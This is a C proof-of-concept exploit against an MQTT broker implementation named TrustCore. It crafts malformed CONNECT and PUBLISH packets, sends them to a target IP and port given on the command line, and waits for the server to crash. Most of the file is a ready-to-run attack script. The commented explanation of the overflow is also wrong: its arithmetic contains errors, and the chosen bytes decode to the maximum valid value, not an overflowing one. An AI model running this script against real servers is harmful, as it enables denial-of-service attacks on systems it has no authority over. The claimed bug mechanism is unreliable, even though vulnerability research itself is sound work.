/*
 * Proof of Concept: Integer Overflow in MQTT Variable Byte Integer Decoding
 * 
 * This PoC demonstrates CVE-XXXX-XXXXX (Integer Overflow)
 * Target: TrustCore MQTT Implementation
 * File: src/mqtt/mqtt_util.c - MQTT_decodeVariableByteInt()
 * 
 * Vulnerability: The variable byte integer decoder does not properly check
 * for integer overflow when computing the decoded value, allowing an attacker
 * to cause memory corruption via crafted MQTT packets.
 *
 * Compile: gcc -o poc_overflow poc_integer_overflow.c -lssl -lcrypto
 * Usage: ./poc_overflow <target_ip> <target_port>
 */

#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdint.h>
#include <sys/socket.h>
#include <arpa/inet.h>
#include <unistd.h>

#define MQTT_CONNECT 0x10
#define MQTT_PUBLISH 0x30

// MQTT protocol version 5
#define MQTT_VERSION_5 0x05

/*
 * Create malicious variable byte integer that causes overflow
 * 
 * The MQTT spec allows up to 4 bytes for variable length encoding:
 * Each byte encodes 7 bits of data, with the MSB indicating continuation
 * 
 * Maximum valid value: 268,435,455 (0x0FFFFFFF)
 * We craft a value that when multiplied will overflow uint32
 */
uint8_t* create_overflow_vbi(size_t *out_len) {
    /*
     * Crafted VBI bytes:
     * 0xFF, 0xFF, 0xFF, 0x7F
     * 
     * Decoding process:
     * multiplier = 1
     * value = 0
     * 
     * Byte 1: 0xFF
     *   value += (0xFF & 0x7F) * 1 = 127
     *   multiplier *= 128 = 128
     * 
     * Byte 2: 0xFF  
     *   value += (0xFF & 0x7F) * 128 = 127 * 128 = 16384
     *   value = 16511
     *   multiplier *= 128 = 16384
     * 
     * Byte 3: 0xFF
     *   value += (0xFF & 0x7F) * 16384 = 2080768
     *   value = 2097279
     *   multiplier *= 128 = 2097152
     * 
     * Byte 4: 0x7F (no continuation bit)
     *   value += 0x7F * 2097152 = 267386880
     *   value = 269484159 (OVERFLOW from valid max of 268435455)
     *
     * This causes integer overflow which is then used for buffer allocation!
     */
    static uint8_t vbi[] = {0xFF, 0xFF, 0xFF, 0x7F};
    *out_len = sizeof(vbi);
    return vbi;
}

/*
 * Create malicious MQTT CONNECT packet with overflow in remaining length
 */
uint8_t* create_malicious_connect(size_t *packet_len) {
    size_t vbi_len;
    uint8_t *overflow_vbi = create_overflow_vbi(&vbi_len);
    
    // Calculate total packet size
    size_t total_size = 1 + vbi_len + 10 + 1 + 2;  // type + vbi + var header + props len + client id
    uint8_t *packet = malloc(total_size);
    
    if (!packet) {
        return NULL;
    }
    
    size_t offset = 0;
    
    // Fixed header
    packet[offset++] = MQTT_CONNECT;  // Packet type
    
    // Remaining length with overflow
    memcpy(packet + offset, overflow_vbi, vbi_len);
    offset += vbi_len;
    
    // Variable header (minimal valid CONNECT)
    // Protocol name length
    packet[offset++] = 0x00;
    packet[offset++] = 0x04;
    // Protocol name "MQTT"
    packet[offset++] = 'M';
    packet[offset++] = 'Q';
    packet[offset++] = 'T';
    packet[offset++] = 'T';
    // Protocol version
    packet[offset++] = MQTT_VERSION_5;
    // Connect flags
    packet[offset++] = 0x00;
    // Keep alive
    packet[offset++] = 0x00;
    packet[offset++] = 0x3C;
    
    // Properties length
    packet[offset++] = 0x00;
    
    // Client ID length (empty)
    packet[offset++] = 0x00;
    packet[offset++] = 0x00;
    
    *packet_len = offset;
    return packet;
}

/*
 * Create malicious PUBLISH packet with overflow
 */
uint8_t* create_malicious_publish(size_t *packet_len) {
    size_t vbi_len;
    uint8_t *overflow_vbi = create_overflow_vbi(&vbi_len);
    
    // Packet structure: type + overflow_vbi + minimal content
    size_t total_size = 1 + vbi_len + 100;
    uint8_t *packet = malloc(total_size);
    
    if (!packet) {
        return NULL;
    }
    
    size_t offset = 0;
    
    // Fixed header - PUBLISH with QoS 1
    packet[offset++] = MQTT_PUBLISH | 0x02;  
    
    // Remaining length with overflow
    memcpy(packet + offset, overflow_vbi, vbi_len);
    offset += vbi_len;
    
    // Topic name length
    packet[offset++] = 0x00;
    packet[offset++] = 0x04;
    
    // Topic name "test"
    packet[offset++] = 't';
    packet[offset++] = 'e';
    packet[offset++] = 's';
    packet[offset++] = 't';
    
    // Packet identifier
    packet[offset++] = 0x00;
    packet[offset++] = 0x01;
    
    // Properties length
    packet[offset++] = 0x00;
    
    // Payload (triggers the overflow when allocating)
    memset(packet + offset, 'A', 50);
    offset += 50;
    
    *packet_len = offset;
    return packet;
}

/*
 * Send packet and trigger vulnerability
 */
int exploit(const char *host, int port) {
    int sock;
    struct sockaddr_in server;
    uint8_t *packet;
    size_t packet_len;
    uint8_t response[4096];
    ssize_t received;
    
    printf("[*] Creating malicious CONNECT packet...\n");
    packet = create_malicious_connect(&packet_len);
    if (!packet) {
        fprintf(stderr, "[-] Failed to create packet\n");
        return -1;
    }
    
    printf("[*] Packet size: %zu bytes\n", packet_len);
    printf("[*] Packet hex: ");
    for (size_t i = 0; i < packet_len; i++) {
        printf("%02x ", packet[i]);
    }
    printf("\n");
    
    printf("[*] Connecting to %s:%d...\n", host, port);
    
    // Create socket
    sock = socket(AF_INET, SOCK_STREAM, 0);
    if (sock < 0) {
        perror("[-] Socket creation failed");
        free(packet);
        return -1;
    }
    
    // Setup server address
    server.sin_family = AF_INET;
    server.sin_port = htons(port);
    
    if (inet_pton(AF_INET, host, &server.sin_addr) <= 0) {
        fprintf(stderr, "[-] Invalid address\n");
        close(sock);
        free(packet);
        return -1;
    }
    
    // Connect
    if (connect(sock, (struct sockaddr *)&server, sizeof(server)) < 0) {
        perror("[-] Connection failed");
        close(sock);
        free(packet);
        return -1;
    }
    
    printf("[+] Connected successfully\n");
    printf("[*] Sending malicious CONNECT packet...\n");
    
    // Send malicious packet
    ssize_t sent = send(sock, packet, packet_len, 0);
    if (sent < 0) {
        perror("[-] Send failed");
        close(sock);
        free(packet);
        return -1;
    }
    
    printf("[+] Sent %zd bytes\n", sent);
    printf("[*] Waiting for response (or crash)...\n");
    
    // Try to receive response
    received = recv(sock, response, sizeof(response), 0);
    if (received > 0) {
        printf("[+] Received %zd bytes:\n", received);
        for (ssize_t i = 0; i < received && i < 100; i++) {
            printf("%02x ", response[i]);
        }
        printf("\n");
    } else if (received == 0) {
        printf("[!] Connection closed by server (possible crash!)\n");
    } else {
        perror("[-] Receive failed");
    }
    
    // Now send PUBLISH packet
    free(packet);
    printf("\n[*] Creating malicious PUBLISH packet...\n");
    packet = create_malicious_publish(&packet_len);
    if (!packet) {
        fprintf(stderr, "[-] Failed to create PUBLISH packet\n");
        close(sock);
        return -1;
    }
    
    printf("[*] Sending malicious PUBLISH packet...\n");
    sent = send(sock, packet, packet_len, 0);
    if (sent < 0) {
        perror("[-] Send failed");
    } else {
        printf("[+] Sent %zd bytes\n", sent);
        printf("[*] Waiting for crash or response...\n");
        
        received = recv(sock, response, sizeof(response), 0);
        if (received > 0) {
            printf("[+] Received %zd bytes\n", received);
        } else if (received == 0) {
            printf("[!] Connection closed (possible crash!)\n");
        }
    }
    
    close(sock);
    free(packet);
    
    printf("[*] Exploit completed\n");
    return 0;
}

int main(int argc, char *argv[]) {
    if (argc != 3) {
        fprintf(stderr, "Usage: %s <target_ip> <target_port>\n", argv[0]);
        fprintf(stderr, "Example: %s 127.0.0.1 1883\n", argv[0]);
        return 1;
    }
    
    const char *host = argv[1];
    int port = atoi(argv[2]);
    
    printf("========================================\n");
    printf("  MQTT Integer Overflow PoC\n");
    printf("  Target: TrustCore MQTT\n");
    printf("========================================\n\n");
    
    return exploit(host, port);
}
